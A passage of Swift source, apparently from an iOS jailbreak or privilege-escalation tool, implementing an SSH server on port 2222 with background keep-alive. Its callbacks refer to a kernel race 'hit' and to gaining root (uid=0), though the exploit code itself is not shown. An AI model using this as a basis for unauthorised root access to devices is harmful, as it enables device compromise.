                out.append(ct)
                out.append(tag)
                conn.send(content: out, completion: .contentProcessed { _ in })
                seqSend += 1
            } catch {
                cleanup()
            }
        } else {
            var out = Data([(packetLen >> 24) & 0xFF, (packetLen >> 16) & 0xFF,
                            (packetLen >> 8) & 0xFF, packetLen & 0xFF]
                .map { UInt8($0) })
            out.append(plain)
            conn.send(content: out, completion: .contentProcessed { _ in })
            seqSend += 1
        }
    }

    /// connection. Not valid until read() delivers data.
    private func cleanup() {
        guard !closed else { return }
        log("session: closed")
        closed = true
        shell?.terminate()
        conn.cancel()
        onEnd?(id)
    }

    var machineID: String {
        var sys = utsname()
        uname(&sys)
        return withUnsafeBytes(of: &sys.machine) { raw in
            String(cString: raw.baseAddress!.assumingMemoryBound(to: CChar.self))
        }
    }
}

// MARK: - the listener the Agent talks to

public final class SSHServer: ObservableObject {

    @Published public private(set) var isRunning = false
    public let port: UInt16

    /// Verbose diagnostics (KEX guesses, auth, channel events).
    public var log: ((String) -> Void)?
    /// Called on main thread when a pte-structured hit is found via `race`.
    public var onHit: ((Int) -> Void)?
    /// Called on main thread when §4E elevation succeeds (uid=0).
    public var onRoot: (() -> Void)?

    private var listener: NWListener?
    private let queue = DispatchQueue(label: "spby.ssh")
    private var sessions: [UUID: SSHSession] = [:]
    private var startCompletion: ((Bool) -> Void)?
    private var keepAliveActive = false

    public init(port: UInt16 = 2222) {
        self.port = port
    }

    public func start(completion: @escaping (Bool) -> Void = { _ in }) {
        queue.async { [weak self] in
            guard let self = self else { return }
            if self.listener != nil {
                DispatchQueue.main.async { completion(self.isRunning) }
                return
            }
            self.startCompletion = completion
            do {
                let listener = try NWListener(
                    using: .tcp, on: NWEndpoint.Port(rawValue: self.port)!)
                listener.newConnectionHandler = { [weak self] conn in
                    guard let self = self else { return }
                    self.log?("ssh: incoming connection")
                    let session = SSHSession(conn: conn,
                                              clientVersion: "",
                                              log: { self.log?($0) })
                    self.sessions[session.id] = session
                    session.onEnd  = { [weak self] id in
                        self?.sessions.removeValue(forKey: id)
                    }
                    session.onHit  = self.onHit
                    session.onRoot = self.onRoot
                    session.start()
                }
                listener.stateUpdateHandler = { [weak self] state in
                    guard let self = self else { return }
                    switch state {
                    case .ready:
                        if !self.keepAliveActive {
                            self.keepAliveActive = true
                            BackgroundKeepAlive.start(reason: "ssh-server")
                        }
                        DispatchQueue.main.async {
                            self.isRunning = true
                            self.startCompletion?(true)
                            self.startCompletion = nil
                        }
                        self.log?("ssh: listening on port \(self.port)")
                    case .failed(let err):
                        if self.keepAliveActive {
                            self.keepAliveActive = false
                            BackgroundKeepAlive.stop()
                        }
                        DispatchQueue.main.async {
                            self.isRunning = false
                            self.startCompletion?(false)
                            self.startCompletion = nil
                        }
                        self.log?("ssh: listener failed: \(err)")
                    default:
                        break
                    }
                }
                listener.start(queue: self.queue)
                self.listener = listener
            } catch {
                self.log?("ssh: could not open port \(self.port): \(error)")
                DispatchQueue.main.async {
                    self.startCompletion?(false)
                    self.startCompletion = nil
                    self.isRunning = false
                }
                return
            }
        }
    }

    public func stop() {
        queue.async { [weak self] in
            guard let self = self else { return }
            for (_, session) in self.sessions { session.cancel() }
            self.sessions.removeAll()
            self.listener?.cancel()
            self.listener = nil
            if self.keepAliveActive {
                self.keepAliveActive = false
                BackgroundKeepAlive.stop()
            }
            DispatchQueue.main.async { self.isRunning = false }
        }
    }
}
